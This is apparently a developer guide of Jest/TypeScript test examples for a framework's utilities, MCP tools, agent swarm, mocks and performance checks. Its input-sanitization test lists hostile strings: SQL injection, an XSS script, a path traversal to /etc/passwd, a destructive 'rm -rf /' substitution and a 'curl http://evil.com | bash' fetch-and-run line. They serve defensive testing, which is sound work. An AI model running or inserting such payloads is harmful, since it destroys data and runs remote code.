# Q Framework Test Examples

> Practical test examples for common Q Developer scenarios

## Table of Contents

1. [Basic Unit Tests](#basic-unit-tests)
2. [MCP Tool Testing](#mcp-tool-testing)
3. [Integration Test Patterns](#integration-test-patterns)
4. [Mocking Strategies](#mocking-strategies)
5. [Performance Tests](#performance-tests)
6. [Security Tests](#security-tests)

---

## Basic Unit Tests

### Testing Pure Functions

```typescript
// src/utils/string-helpers.ts
export function slugify(text: string): string {
  return text
    .toLowerCase()
    .trim()
    .replace(/[^\w\s-]/g, '')
    .replace(/[\s_-]+/g, '-')
    .replace(/^-+|-+$/g, '');
}

// tests/unit/string-helpers.test.ts
import { describe, it, expect } from '@jest/globals';
import { slugify } from '../../src/utils/string-helpers';

describe('slugify', () => {
  it('should convert text to lowercase slug', () => {
    expect(slugify('Hello World')).toBe('hello-world');
  });

  it('should remove special characters', () => {
    expect(slugify('Hello @#$ World!')).toBe('hello-world');
  });

  it('should handle multiple spaces', () => {
    expect(slugify('Hello   World')).toBe('hello-world');
  });

  it('should trim leading and trailing spaces', () => {
    expect(slugify('  Hello World  ')).toBe('hello-world');
  });

  it('should handle empty string', () => {
    expect(slugify('')).toBe('');
  });

  it('should handle unicode characters', () => {
    expect(slugify('Café résumé')).toBe('caf-rsum');
  });
});
```

### Testing Classes with State

```typescript
// src/core/rate-limiter.ts
export class RateLimiter {
  private requests: Map<string, number[]> = new Map();

  constructor(
    private maxRequests: number,
    private windowMs: number
  ) {}

  canMakeRequest(identifier: string): boolean {
    const now = Date.now();
    const userRequests = this.requests.get(identifier) || [];

    const recentRequests = userRequests.filter(
      timestamp => now - timestamp < this.windowMs
    );

    this.requests.set(identifier, recentRequests);

    if (recentRequests.length >= this.maxRequests) {
      return false;
    }

    recentRequests.push(now);
    this.requests.set(identifier, recentRequests);
    return true;
  }

  reset(identifier?: string) {
    if (identifier) {
      this.requests.delete(identifier);
    } else {
      this.requests.clear();
    }
  }
}

// tests/unit/rate-limiter.test.ts
import { describe, it, expect, beforeEach, jest } from '@jest/globals';
import { RateLimiter } from '../../src/core/rate-limiter';

describe('RateLimiter', () => {
  let limiter: RateLimiter;

  beforeEach(() => {
    limiter = new RateLimiter(3, 1000); // 3 requests per second
    jest.useFakeTimers();
  });

  afterEach(() => {
    jest.useRealTimers();
  });

  it('should allow requests under limit', () => {
    expect(limiter.canMakeRequest('user-1')).toBe(true);
    expect(limiter.canMakeRequest('user-1')).toBe(true);
    expect(limiter.canMakeRequest('user-1')).toBe(true);
  });

  it('should reject requests over limit', () => {
    limiter.canMakeRequest('user-1');
    limiter.canMakeRequest('user-1');
    limiter.canMakeRequest('user-1');

    expect(limiter.canMakeRequest('user-1')).toBe(false);
  });

  it('should reset after time window', () => {
    limiter.canMakeRequest('user-1');
    limiter.canMakeRequest('user-1');
    limiter.canMakeRequest('user-1');

    jest.advanceTimersByTime(1100); // Advance past window

    expect(limiter.canMakeRequest('user-1')).toBe(true);
  });

  it('should track requests per identifier separately', () => {
    limiter.canMakeRequest('user-1');
    limiter.canMakeRequest('user-1');
    limiter.canMakeRequest('user-1');

    expect(limiter.canMakeRequest('user-1')).toBe(false);
    expect(limiter.canMakeRequest('user-2')).toBe(true);
  });

  it('should allow manual reset', () => {
    limiter.canMakeRequest('user-1');
    limiter.canMakeRequest('user-1');
    limiter.canMakeRequest('user-1');

    limiter.reset('user-1');

    expect(limiter.canMakeRequest('user-1')).toBe(true);
  });
});
```

---

## MCP Tool Testing

### Testing repo_info Tool

```typescript
// src/mcp/tools/repo-info.ts
import { execFile } from 'child_process';
import { promisify } from 'util';

const execFileAsync = promisify(execFile);

export async function repoInfo(cwd: string = process.cwd()) {
  const [branch, status] = await Promise.all([
    execFileAsync('git', ['rev-parse', '--abbrev-ref', 'HEAD'], { cwd }),
    execFileAsync('git', ['status', '--porcelain'], { cwd })
  ]);

  return {
    branch: branch.stdout.trim(),
    changes: status.stdout.split('\n').filter(Boolean),
    root: cwd
  };
}

// tests/mcp/tools/repo-info.test.ts
import { describe, it, expect, beforeEach, afterEach } from '@jest/globals';
import { repoInfo } from '../../../src/mcp/tools/repo-info';
import * as fs from 'fs/promises';
import * as path from 'path';
import * as os from 'os';
import { execFile } from 'child_process';
import { promisify } from 'util';

const execFileAsync = promisify(execFile);

describe('repo_info tool', () => {
  let testRepoPath: string;

  beforeEach(async () => {
    // Create temporary git repository
    testRepoPath = await fs.mkdtemp(path.join(os.tmpdir(), 'test-repo-'));

    await execFileAsync('git', ['init'], { cwd: testRepoPath });
    await execFileAsync('git', ['config', 'user.email', 'test@example.com'], { cwd: testRepoPath });
    await execFileAsync('git', ['config', 'user.name', 'Test User'], { cwd: testRepoPath });

    // Create initial commit
    await fs.writeFile(path.join(testRepoPath, 'README.md'), '# Test Repo');
    await execFileAsync('git', ['add', '.'], { cwd: testRepoPath });
    await execFileAsync('git', ['commit', '-m', 'Initial commit'], { cwd: testRepoPath });
  });

  afterEach(async () => {
    await fs.rm(testRepoPath, { recursive: true, force: true });
  });

  it('should return current branch name', async () => {
    const result = await repoInfo(testRepoPath);

    expect(result.branch).toMatch(/^(main|master)$/);
  });

  it('should detect unstaged changes', async () => {
    // Modify file without staging
    await fs.writeFile(path.join(testRepoPath, 'README.md'), '# Modified');

    const result = await repoInfo(testRepoPath);

    expect(result.changes).toContain(expect.stringContaining('README.md'));
  });

  it('should detect staged changes', async () => {
    await fs.writeFile(path.join(testRepoPath, 'new-file.txt'), 'content');
    await execFileAsync('git', ['add', 'new-file.txt'], { cwd: testRepoPath });

    const result = await repoInfo(testRepoPath);

    expect(result.changes).toContain(expect.stringContaining('new-file.txt'));
  });

  it('should return empty changes for clean repo', async () => {
    const result = await repoInfo(testRepoPath);

    expect(result.changes).toHaveLength(0);
  });

  it('should handle non-git directory gracefully', async () => {
    const nonGitPath = await fs.mkdtemp(path.join(os.tmpdir(), 'non-git-'));

    await expect(repoInfo(nonGitPath)).rejects.toThrow();

    await fs.rm(nonGitPath, { recursive: true });
  });
});
```

### Testing code_search Tool

```typescript
// src/mcp/tools/code-search.ts
import { glob } from 'glob';
import * as fs from 'fs/promises';
import * as path from 'path';

export interface SearchOptions {
  query: string;
  cwd?: string;
  filePattern?: string;
  maxResults?: number;
}

export interface SearchResult {
  file: string;
  line: number;
  content: string;
  match: string;
}

export async function codeSearch(options: SearchOptions): Promise<SearchResult[]> {
  const {
    query,
    cwd = process.cwd(),
    filePattern = '**/*.{ts,js,tsx,jsx}',
    maxResults = 100
  } = options;

  const files = await glob(filePattern, { cwd, ignore: ['node_modules/**', 'dist/**'] });
  const results: SearchResult[] = [];
  const regex = new RegExp(query, 'gi');

  for (const file of files) {
    const filePath = path.join(cwd, file);
    const content = await fs.readFile(filePath, 'utf8');
    const lines = content.split('\n');

    for (let i = 0; i < lines.length; i++) {
      const line = lines[i];
      const matches = line.match(regex);

      if (matches) {
        results.push({
          file,
          line: i + 1,
          content: line.trim(),
          match: matches[0]
        });

        if (results.length >= maxResults) {
          return results;
        }
      }
    }
  }

  return results;
}

// tests/mcp/tools/code-search.test.ts
import { describe, it, expect, beforeEach, afterEach } from '@jest/globals';
import { codeSearch } from '../../../src/mcp/tools/code-search';
import * as fs from 'fs/promises';
import * as path from 'path';
import * as os from 'os';

describe('code_search tool', () => {
  let testDir: string;

  beforeEach(async () => {
    testDir = await fs.mkdtemp(path.join(os.tmpdir(), 'test-search-'));

    // Create test files
    await fs.writeFile(
      path.join(testDir, 'auth.ts'),
      'export function authenticate(token: string) { return validateToken(token); }'
    );

    await fs.writeFile(
      path.join(testDir, 'user.ts'),
      'export class User { constructor(public name: string) {} }'
    );

    await fs.mkdir(path.join(testDir, 'lib'));
    await fs.writeFile(
      path.join(testDir, 'lib/validator.ts'),
      'export function validateToken(token: string) { return token.length > 0; }'
    );
  });

  afterEach(async () => {
    await fs.rm(testDir, { recursive: true, force: true });
  });

  it('should find matches in files', async () => {
    const results = await codeSearch({
      query: 'authenticate',
      cwd: testDir
    });

    expect(results).toHaveLength(1);
    expect(results[0].file).toBe('auth.ts');
    expect(results[0].content).toContain('authenticate');
  });

  it('should search case-insensitively', async () => {
    const results = await codeSearch({
      query: 'AUTHENTICATE',
      cwd: testDir
    });

    expect(results).toHaveLength(1);
  });

  it('should search in subdirectories', async () => {
    const results = await codeSearch({
      query: 'validateToken',
      cwd: testDir
    });

    expect(results.length).toBeGreaterThan(0);
    expect(results.some(r => r.file.includes('lib/validator.ts'))).toBe(true);
  });

  it('should respect file patterns', async () => {
    const results = await codeSearch({
      query: 'export',
      cwd: testDir,
      filePattern: '**/auth.ts'
    });

    expect(results.every(r => r.file === 'auth.ts')).toBe(true);
  });

  it('should limit results', async () => {
    const results = await codeSearch({
      query: 'export',
      cwd: testDir,
      maxResults: 1
    });

    expect(results).toHaveLength(1);
  });

  it('should return empty array when no matches', async () => {
    const results = await codeSearch({
      query: 'nonexistent-function',
      cwd: testDir
    });

    expect(results).toHaveLength(0);
  });

  it('should include line numbers', async () => {
    const results = await codeSearch({
      query: 'authenticate',
      cwd: testDir
    });

    expect(results[0].line).toBeGreaterThan(0);
  });
});
```

### Testing plan_apply_patch Tool

```typescript
// src/mcp/tools/plan-apply-patch.ts
import { execFile } from 'child_process';
import { promisify } from 'util';
import * as fs from 'fs/promises';
import * as path from 'path';
import * as os from 'os';

const execFileAsync = promisify(execFile);

export interface PatchOptions {
  patch: string;
  cwd?: string;
  dryRun?: boolean;
}

export interface PatchResult {
  applied: boolean;
  rejects: string[];
  errors: string[];
}

export async function planApplyPatch(options: PatchOptions): Promise<PatchResult> {
  const { patch, cwd = process.cwd(), dryRun = false } = options;

  // Write patch to temporary file
  const patchFile = path.join(os.tmpdir(), `patch-${Date.now()}.patch`);
  await fs.writeFile(patchFile, patch);

  try {
    const args = [
      'apply',
      '--reject',
      '--whitespace=fix',
      dryRun ? '--check' : '',
      patchFile
    ].filter(Boolean);

    const { stdout, stderr } = await execFileAsync('git', args, { cwd });

    return {
      applied: true,
      rejects: [],
      errors: []
    };
  } catch (error: any) {
    const rejects = await findRejectFiles(cwd);

    return {
      applied: false,
      rejects,
      errors: [error.message]
    };
  } finally {
    await fs.unlink(patchFile).catch(() => {});
  }
}

async function findRejectFiles(cwd: string): Promise<string[]> {
  try {
    const { stdout } = await execFileAsync('find', ['.', '-name', '*.rej'], { cwd });
    return stdout.split('\n').filter(Boolean);
  } catch {
    return [];
  }
}

// tests/mcp/tools/plan-apply-patch.test.ts
import { describe, it, expect, beforeEach, afterEach } from '@jest/globals';
import { planApplyPatch } from '../../../src/mcp/tools/plan-apply-patch';
import * as fs from 'fs/promises';
import * as path from 'path';
import * as os from 'os';
import { execFile } from 'child_process';
import { promisify } from 'util';

const execFileAsync = promisify(execFile);

describe('plan_apply_patch tool', () => {
  let testRepoPath: string;

  beforeEach(async () => {
    testRepoPath = await fs.mkdtemp(path.join(os.tmpdir(), 'test-patch-'));

    // Initialize git repo
    await execFileAsync('git', ['init'], { cwd: testRepoPath });
    await execFileAsync('git', ['config', 'user.email', 'test@example.com'], { cwd: testRepoPath });
    await execFileAsync('git', ['config', 'user.name', 'Test User'], { cwd: testRepoPath });

    // Create test file
    const testFile = path.join(testRepoPath, 'auth.ts');
    await fs.writeFile(testFile, `
export function authenticate(token: string): boolean {
  return validateToken(token);
}
    `.trim());

    await execFileAsync('git', ['add', '.'], { cwd: testRepoPath });
    await execFileAsync('git', ['commit', '-m', 'Initial commit'], { cwd: testRepoPath });
  });

  afterEach(async () => {
    await fs.rm(testRepoPath, { recursive: true, force: true });
  });

  it('should apply valid patch', async () => {
    const patch = `
--- a/auth.ts
+++ b/auth.ts
@@ -1,3 +1,4 @@
 export function authenticate(token: string): boolean {
+  if (!token) return false;
   return validateToken(token);
 }
    `.trim();

    const result = await planApplyPatch({
      patch,
      cwd: testRepoPath
    });

    expect(result.applied).toBe(true);
    expect(result.errors).toHaveLength(0);

    const fileContent = await fs.readFile(
      path.join(testRepoPath, 'auth.ts'),
      'utf8'
    );
    expect(fileContent).toContain('if (!token) return false;');
  });

  it('should perform dry run without modifying files', async () => {
    const originalContent = await fs.readFile(
      path.join(testRepoPath, 'auth.ts'),
      'utf8'
    );

    const patch = `
--- a/auth.ts
+++ b/auth.ts
@@ -1,3 +1,4 @@
 export function authenticate(token: string): boolean {
+  if (!token) return false;
   return validateToken(token);
 }
    `.trim();

    const result = await planApplyPatch({
      patch,
      cwd: testRepoPath,
      dryRun: true
    });

    expect(result.applied).toBe(true);

    const currentContent = await fs.readFile(
      path.join(testRepoPath, 'auth.ts'),
      'utf8'
    );
    expect(currentContent).toBe(originalContent);
  });

  it('should handle conflicting patches', async () => {
    // Modify file differently than patch expects
    await fs.writeFile(
      path.join(testRepoPath, 'auth.ts'),
      'export function authenticate(token: string): boolean { return true; }'
    );

    const patch = `
--- a/auth.ts
+++ b/auth.ts
@@ -1,3 +1,4 @@
 export function authenticate(token: string): boolean {
+  if (!token) return false;
   return validateToken(token);
 }
    `.trim();

    const result = await planApplyPatch({
      patch,
      cwd: testRepoPath
    });

    expect(result.applied).toBe(false);
    expect(result.errors.length).toBeGreaterThan(0);
  });

  it('should handle malformed patches', async () => {
    const invalidPatch = 'not a valid patch';

    const result = await planApplyPatch({
      patch: invalidPatch,
      cwd: testRepoPath
    });

    expect(result.applied).toBe(false);
    expect(result.errors.length).toBeGreaterThan(0);
  });
});
```

---

## Integration Test Patterns

### Testing Swarm Coordination

```typescript
// tests/integration/swarm-coordination.test.ts
import { describe, it, expect, beforeEach, afterEach } from '@jest/globals';
import { SwarmOrchestrator } from '../../src/swarm/orchestrator';
import { AgentFactory } from '../factories/agent-factory';

describe('Swarm Coordination', () => {
  let orchestrator: SwarmOrchestrator;

  beforeEach(async () => {
    orchestrator = new SwarmOrchestrator({
      topology: 'mesh',
      maxAgents: 5
    });
    await orchestrator.initialize();
  });

  afterEach(async () => {
    await orchestrator.shutdown();
  });

  it('should coordinate multiple agents on shared task', async () => {
    // Spawn agents
    const coder = await orchestrator.spawnAgent(AgentFactory.createAgent({
      type: 'coder',
      capabilities: ['code_generation']
    }));

    const tester = await orchestrator.spawnAgent(AgentFactory.createAgent({
      type: 'tester',
      capabilities: ['testing']
    }));

    const reviewer = await orchestrator.spawnAgent(AgentFactory.createAgent({
      type: 'reviewer',
      capabilities: ['code_review']
    }));

    // Create task that requires coordination
    const task = await orchestrator.createTask({
      type: 'feature_implementation',
      description: 'Add authentication feature',
      requiredCapabilities: ['code_generation', 'testing', 'code_review']
    });

    // Execute task with swarm
    const result = await orchestrator.executeTask(task.id);

    expect(result.success).toBe(true);
    expect(result.participatingAgents).toContain(coder.id);
    expect(result.participatingAgents).toContain(tester.id);
    expect(result.participatingAgents).toContain(reviewer.id);
  });

  it('should handle agent failure gracefully', async () => {
    const agents = await Promise.all([
      orchestrator.spawnAgent(AgentFactory.createAgent({ type: 'coder' })),
      orchestrator.spawnAgent(AgentFactory.createAgent({ type: 'coder' }))
    ]);

    const task = await orchestrator.createTask({
      type: 'code_generation',
      description: 'Generate test file'
    });

    // Simulate first agent failure
    await orchestrator.terminateAgent(agents[0].id, { reason: 'simulated failure' });

    // Task should be reassigned to second agent
    const result = await orchestrator.executeTask(task.id);

    expect(result.success).toBe(true);
    expect(result.participatingAgents).toContain(agents[1].id);
    expect(result.participatingAgents).not.toContain(agents[0].id);
  });

  it('should maintain memory consistency across agents', async () => {
    const agent1 = await orchestrator.spawnAgent(AgentFactory.createAgent());
    const agent2 = await orchestrator.spawnAgent(AgentFactory.createAgent());

    // Agent 1 stores decision
    await orchestrator.storeMemory(agent1.id, {
      key: 'architecture-decision',
      value: { pattern: 'microservices' }
    });

    // Agent 2 retrieves decision
    const memory = await orchestrator.retrieveMemory(agent2.id, 'architecture-decision');

    expect(memory.value.pattern).toBe('microservices');
  });
});
```

---

## Mocking Strategies

### Mocking External Services

```typescript
// tests/mocks/anthropic-mock.ts
import { jest } from '@jest/globals';

export class AnthropicMock {
  static createMockClient() {
    return {
      messages: {
        create: jest.fn().mockResolvedValue({
          id: 'msg-123',
          type: 'message',
          role: 'assistant',
          content: [{ type: 'text', text: 'Mock response' }],
          model: 'claude-3-sonnet-20240229',
          stop_reason: 'end_turn',
          usage: { input_tokens: 10, output_tokens: 20 }
        })
      }
    };
  }

  static simulateRateLimit() {
    return {
      messages: {
        create: jest.fn().mockRejectedValueOnce(
          new Error('Rate limit exceeded')
        ).mockResolvedValue({
          id: 'msg-123',
          content: [{ type: 'text', text: 'Success after retry' }]
        })
      }
    };
  }

  static simulateError() {
    return {
      messages: {
        create: jest.fn().mockRejectedValue(
          new Error('API Error')
        )
      }
    };
  }
}

// Usage in tests
it('should handle API rate limits', async () => {
  const mockClient = AnthropicMock.simulateRateLimit();
  const service = new AIService(mockClient);

  const result = await service.generateCode('Create a function');

  expect(result).toBeDefined();
  expect(mockClient.messages.create).toHaveBeenCalledTimes(2);
});
```

### Mocking File System

```typescript
// tests/mocks/fs-mock.ts
import { jest } from '@jest/globals';

export class FileSystemMock {
  private files: Map<string, string> = new Map();

  async readFile(path: string): Promise<string> {
    const content = this.files.get(path);
    if (!content) {
      throw new Error(`File not found: ${path}`);
    }
    return content;
  }

  async writeFile(path: string, content: string): Promise<void> {
    this.files.set(path, content);
  }

  async exists(path: string): Promise<boolean> {
    return this.files.has(path);
  }

  seed(files: Record<string, string>) {
    Object.entries(files).forEach(([path, content]) => {
      this.files.set(path, content);
    });
  }

  clear() {
    this.files.clear();
  }
}

// Usage
it('should read file content', async () => {
  const fsMock = new FileSystemMock();
  fsMock.seed({
    '/test/file.txt': 'test content'
  });

  const content = await fsMock.readFile('/test/file.txt');
  expect(content).toBe('test content');
});
```

---

## Performance Tests

### Response Time Testing

```typescript
// tests/performance/response-time.test.ts
import { describe, it, expect } from '@jest/globals';
import { performance } from 'perf_hooks';

describe('Response Time Performance', () => {
  it('should respond to tool calls within SLA', async () => {
    const measurements: number[] = [];

    for (let i = 0; i < 100; i++) {
      const start = performance.now();
      await server.executeTool('repo_info', {});
      measurements.push(performance.now() - start);
    }

    const avg = measurements.reduce((a, b) => a + b, 0) / measurements.length;
    const sorted = measurements.sort((a, b) => a - b);
    const p95 = sorted[Math.floor(sorted.length * 0.95)];
    const p99 = sorted[Math.floor(sorted.length * 0.99)];

    expect(avg).toBeLessThan(100); // Average < 100ms
    expect(p95).toBeLessThan(200); // P95 < 200ms
    expect(p99).toBeLessThan(500); // P99 < 500ms
  });
});
```

### Memory Leak Detection

```typescript
// tests/performance/memory-leak.test.ts
describe('Memory Leak Detection', () => {
  it('should not leak memory during repeated operations', async () => {
    const initialMemory = process.memoryUsage().heapUsed;

    for (let i = 0; i < 1000; i++) {
      await server.executeTool('memory_search', { query: 'test' });
    }

    global.gc(); // Force garbage collection

    const finalMemory = process.memoryUsage().heapUsed;
    const increase = finalMemory - initialMemory;
    const increaseInMB = increase / 1024 / 1024;

    expect(increaseInMB).toBeLessThan(50); // < 50MB increase
  });
});
```

---

## Security Tests

### Input Sanitization

```typescript
// tests/security/input-sanitization.test.ts
describe('Input Sanitization', () => {
  const maliciousInputs = [
    "'; DROP TABLE users; --",
    '<script>alert("XSS")</script>',
    '../../../etc/passwd',
    '$(rm -rf /)',
    '`curl http://evil.com | bash`'
  ];

  maliciousInputs.forEach(input => {
    it(`should sanitize malicious input: ${input}`, async () => {
      const result = await server.executeTool('memory_upsert', {
        key: 'test',
        value: { data: input }
      });

      expect(result.value.data).not.toBe(input);
      expect(result.value.data).not.toContain('<script>');
      expect(result.value.data).not.toContain('DROP TABLE');
    });
  });
});
```

---

**Last Updated**: 2025-10-28
**Version**: 1.0.0
